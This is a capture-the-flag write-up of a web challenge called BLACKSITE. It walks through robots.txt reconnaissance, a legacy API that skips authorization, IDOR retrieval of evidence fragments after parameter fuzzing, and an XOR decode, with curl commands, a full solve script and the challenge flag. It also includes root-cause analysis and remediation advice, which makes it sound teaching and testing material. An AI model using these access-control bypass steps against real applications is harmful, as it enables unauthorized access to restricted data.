- **Target:** `blacksite.breachpoint.live`
- **Credentials:** `agent.rivera@blacksite.gov / Recover2019! (provided)`
- **Vuln classes:** Broken access control (parallel legacy API), IDOR, client-side authorization gating, weak XOR crypto

<p class="flag"><span>Flag</span><code>BREACH{1nc!d3nt_17_n3v3rR_d373t3s}</code></p>

## 1. Challenge description

*An incident has mysteriously disappeared from the BLACKSITE archive. Official records claim that Incident 017 was purged, but references to the incident still appear throughout the system. You've been given access to the archive. Investigate the system, follow the surviving references, and uncover the evidence that was never supposed to remain.*

The brief hands us valid analyst credentials, so this is not an authentication challenge. The hint that matters is “references to the incident still appear throughout the system” — the record was removed from one view, not from the data store.

## 2. Reconnaissance

The root path redirects to `/login`. Before authenticating, check the obvious unauthenticated surface. `robots.txt` is doing us a favour:

```
$ curl -s https://blacksite.breachpoint.live/robots.txt
User-agent: *
Disallow: /legacy
Disallow: /legacy/api
Disallow: /old-archive
```

Three paths the operators did not want indexed. `/old-archive` is a 404 and `/legacy/api` has no index handler, but `/legacy` returns a 302 — it exists and it wants a session. Park that and log in.

> Response headers show `X-Powered-By: Express` behind nginx, so we are looking at a Node application with `connect.sid` session cookies.

## 3. Authenticated enumeration

```
$ curl -si -c cookies.txt -X POST https://blacksite.breachpoint.live/login \
       --data-urlencode 'email=agent.rivera@blacksite.gov' \
       --data-urlencode 'password=Recover2019!'
HTTP/1.1 302 Found
Location: /dashboard
Set-Cookie: connect.sid=s%3AByunYllK8qZkGzRa3TkgLO-ojuFrH53_...; HttpOnly
```

The dashboard lists the incident directory — and the gap is immediate:

| Case ID | Title | Date | Notes |
|---|---|---|---|
| `INC-014` | Substation Grid Intrusion | 2018-11-02 |  |
| `INC-015` | Internal Data Exposure | 2019-01-19 |  |
| `INC-016` | Comms Intercept — Node 7 | 2019-03-08 | links to **INC-017** |
| `INC-017` | **missing from index** | — | “Records Purged: 1” |
| `INC-018` | Facility Lockdown — East Wing | 2019-05-22 | links to **INC-017** |
| `INC-019` | Credential Rotation Failure | 2019-09-14 |  |

Two surviving records still carry hyperlinks to `/incident/017`: INC-016 calls it “classification restricted — record unavailable in current archive” and INC-018 refers to it as the “previous incident”. Those are the surviving references the brief mentions. Following them directly fails:

```
$ curl -s -b cookies.txt -o /dev/null -w '%{http_code}\n' \
       https://blacksite.breachpoint.live/incident/017
404
```

So the primary application does enforce the restriction. The record is hidden at the presentation layer, which tells us nothing about whether the data is still there.

## 4. The legacy interface

Back to `/legacy`, which now loads with our session. It is a deliberately stale “Legacy Archive Terminal” (`last build: 2019.03.02 // do not modify`) with its own lookup form. The inline JavaScript reveals the endpoint it calls:

```
const res = await fetch('/legacy/api/records?id=' + encodeURIComponent(id));
```

This is a second, independent read path into the same data store. The key question for any parallel API: does it re-implement the access control of the main application? It does not.

```
$ curl -s -b cookies.txt \
       'https://blacksite.breachpoint.live/legacy/api/records?id=017'
{
  "id": "017",
  "title": "Incident 017",
  "classification": "TOP SECRET",
  "status": "PURGED",
  "recoveryStatus": "PARTIAL",
  "note": "Three evidence fragments survived backup shard decay.
           Fragments must be combined, not read independently.",
  "fragments": ["FRAG-7A", "FRAG-7B", "FRAG-7C"]
}
```

Incident 017 was never deleted — it was de-indexed. The legacy API returns it with full metadata and names three evidence fragments.

The legacy page also links to `/legacy/vault`, a “Recovery Vault” that accepts a reconstructed recovery code. Its script shows the two-step flow we will need at the end: `POST /legacy/api/recovery`, then `GET /legacy/api/final-evidence`.

## 5. Recovering the fragments

The fragment IDs are not records — `/legacy/api/records?id=FRAG-7A` returns `no record for id FRAG-7A`. Probing sibling routes under `/legacy/api/` finds a separate handler, and its error message is the tell:

```
$ curl -s -b cookies.txt https://blacksite.breachpoint.live/legacy/api/evidence
{"error":"unknown fragment id"}
```

It expects a fragment identifier, but not under the `id` name the other endpoint uses. A short parameter-name fuzz settles it:

- **Query string:** **Response**
- **`?id=FRAG-7A`:** `{"error":"unknown fragment id"}`
- **`?frag=FRAG-7A`:** `{"error":"unknown fragment id"}`
- **`?name=FRAG-7A`:** `{"error":"unknown fragment id"}`
- **`?fragment=FRAG-7A`:** `{"fragment":"FRAG-7A","type":"KEY",...}`

The parameter is `fragment`. No per-fragment authorization check exists, so all three come out by direct reference:

```
$ for f in FRAG-7A FRAG-7B FRAG-7C; do
>   curl -s -b cookies.txt \
>     "https://blacksite.breachpoint.live/legacy/api/evidence?fragment=$f"
> done
{"fragment":"FRAG-7A","type":"KEY",
 "content":"NODE KEY: SHADOWNODE"}
{"fragment":"FRAG-7B","type":"METHOD",
 "content":"RECONSTRUCTION METHOD: Take the hex bytes in FRAG-7C. XOR each
            byte, in order, with the NODE KEY from FRAG-7A (repeat the key as
            needed). Read the result as ASCII, left to right. Do not reverse
            or reorder."}
{"fragment":"FRAG-7C","type":"CIPHERTEXT",
 "content":"1a06020d0b12001b7474640604120a050a0a0800070d05"}
```

> `FRAG-7D` returns `unknown fragment id`, confirming the set is complete. The three pieces are exactly what you need and nothing more: a key, the algorithm, and the ciphertext.

## 6. Reconstruction

Repeating-key XOR of the 23 ciphertext bytes against `SHADOWNODE`:

```
ct  = bytes.fromhex('1a06020d0b12001b7474640604120a050a0a0800070d05')
key = b'SHADOWNODE'
print(''.join(chr(c ^ key[i % len(key)]) for i, c in enumerate(ct)))
# INCIDENT017NEVERDELETED
```

The recovery code is `INCIDENT017NEVERDELETED`. Note that with a plaintext this short the key was not strictly necessary: crib-dragging `INCIDENT` against the first eight bytes recovers `SHADOWNO` directly, and the rest follows from the obvious continuation.

## 7. Vault verification and final evidence

Submitting the code flips a verified flag on the server-side session; the evidence endpoint then releases the case file.

```
$ curl -s -b cookies.txt -X POST \
       https://blacksite.breachpoint.live/legacy/api/recovery \
       -H 'Content-Type: application/json' \
       -d '{"code":"INCIDENT017NEVERDELETED"}'
{"success":true,
 "message":"ARCHIVE RECOVERY: SUCCESS. INCIDENT 017 VERIFIED.
            RECONSTRUCTION COMPLETE."}
$ curl -s -b cookies.txt \
       https://blacksite.breachpoint.live/legacy/api/final-evidence
{"caseFile":"RECOVERED","incident":"017","status":"NEVER DELETED",
 "flag":"BREACH{1nc!d3nt_17_n3v3rR_d373t3s}"}
```

Called before verification, `/legacy/api/final-evidence` returns `403` with “Recovery not verified” — so this last gate is real, not merely the hidden button in the vault UI. The button itself is client-side theatre: the page only renders `ACCESS FINAL EVIDENCE` after `data.success`, but nothing stops you calling the endpoint straight from curl once the session is verified.

## 8. Full exploit chain

| # | Action | What it yields |
|---|---|---|
| `1` | Read `robots.txt` | Discloses `/legacy`, `/legacy/api`, `/old-archive` |
| `2` | Log in with the provided analyst credentials | `connect.sid` session; dashboard access |
| `3` | Enumerate the incident directory | INC-017 absent; INC-016 and INC-018 still link to it |
| `4` | `GET /incident/017` | 404 — main app enforces the restriction |
| `5` | `GET /legacy/api/records?id=017` | **Broken access control.** Full 017 metadata and the three fragment IDs |
| `6` | Fuzz `/legacy/api/evidence` parameter names | Correct parameter is `fragment`, not `id` |
| `7` | `GET ?fragment=FRAG-7A\|7B\|7C` | **IDOR.** Node key, reconstruction method, ciphertext |
| `8` | Repeating-key XOR | `INCIDENT017NEVERDELETED` |
| `9` | `POST /legacy/api/recovery` | Session marked verified |
| `10` | `GET /legacy/api/final-evidence` | **Flag** |

## 9. Root cause analysis

### Parallel API with divergent authorization

The real defect is not the hidden record — it is that two code paths read the same store and only one of them checks clearance. `/incident/:id` filters on classification; `/legacy/api/records` does not. The legacy interface was left online during an incomplete migration (“ARCHIVE MIGRATION INCOMPLETE”, “scheduled for decommission”), and the decommission never finished. This is the common shape of the bug in real systems: a v1 API, a mobile endpoint or an internal admin route that predates the authorization model everyone assumes is global.

### De-indexing mistaken for deletion

Removing a row from a listing query is not a purge. The dashboard even advertises the gap (“Records Purged: 1”, “incidents marked as Purged or Reclassified do not appear in the active directory index”), and the dangling references in INC-016 and INC-018 point straight at the omission. If a record must be unreachable, delete it or move it behind a genuinely separate trust boundary.

### Missing object-level authorization on fragments

`/legacy/api/evidence` resolves any fragment ID presented to it without asking whether this analyst may read evidence belonging to a TOP SECRET case. Non-obvious parameter names and unlisted IDs are not access control.

### Authorization decided in the browser

The vault page decides whether to render the final-evidence button from a JSON field in the client. Here the server does additionally check session state, so the gate holds — but the pattern is one step from a real bypass, and an attacker reads the inline script to learn the endpoint either way.

### Secret material split, not protected

Splitting a secret across three fragments adds no security when all three are served by the same under-protected endpoint, and when one fragment helpfully documents the algorithm. XOR against a short ASCII key is encoding, not encryption.

## 10. Remediation

- Decommission the legacy interface, or route it through the same authorization middleware as the primary application. Do not ship two readers of one store with two policies.
- Enforce authorization at the data-access layer rather than per route, so a new endpoint inherits the policy by default instead of by developer discipline.
- Add object-level checks on every direct reference, evidence fragments included, and derive the subject's clearance from the session, never from the request.
- Treat de-indexing as a display concern only. Enforce classification in the query itself, and sweep for dangling cross-references whenever a record is restricted.
- Return a uniform 404 for both “does not exist” and “not authorized” so responses do not confirm that a hidden record is there. The challenge leaks this in its own 404 copy (“may have been purged or reclassified to restricted clearance”).
- Stop relying on obscure parameter names, unlisted IDs or client-side rendering as a security boundary.

## Appendix — one-shot solve script

Reproduces the whole chain from credentials to flag.

```
#!/usr/bin/env python3
"""Breach Point CTF II - BLACKSITE. Full solve."""
import re
import requests
BASE = "https://blacksite.breachpoint.live"
s = requests.Session()
# 1. authenticate with the provided analyst credentials
s.post(f"{BASE}/login", data={
    "email": "agent.rivera@blacksite.gov",
    "password": "Recover2019!",
}, allow_redirects=False)
# 2. the legacy API has no classification check -> purged record 017
rec = s.get(f"{BASE}/legacy/api/records", params={"id": "017"}).json()
print("[+] recovered record:", rec["title"], rec["classification"], rec["status"])
# 3. IDOR each surviving fragment (parameter is "fragment", not "id")
frags = {}
for fid in rec["fragments"]:
    body = s.get(f"{BASE}/legacy/api/evidence",
                 params={"fragment": fid}).json()
    frags[body["type"]] = body["content"]
    print(f"[+] {fid} ({body['type']})")
# 4. reconstruct per FRAG-7B: repeating-key XOR
key = frags["KEY"].split(":")[1].strip().encode()
ct = bytes.fromhex(re.search(r"[0-9a-f]{8,}", frags["CIPHERTEXT"]).group())
codeword = bytes(c ^ key[i % len(key)] for i, c in enumerate(ct)).decode()
print("[+] recovery code:", codeword)
# 5. verify the code, then pull the case file
s.post(f"{BASE}/legacy/api/recovery", json={"code": codeword})
print("[+] flag:", s.get(f"{BASE}/legacy/api/final-evidence").json()["flag"])
# [+] recovered record: Incident 017 TOP SECRET PURGED
# [+] FRAG-7A (KEY)
# [+] FRAG-7B (METHOD)
# [+] FRAG-7C (CIPHERTEXT)
# [+] recovery code: INCIDENT017NEVERDELETED
# [+] flag: BREACH{1nc!d3nt_17_n3v3rR_d373t3s}
```
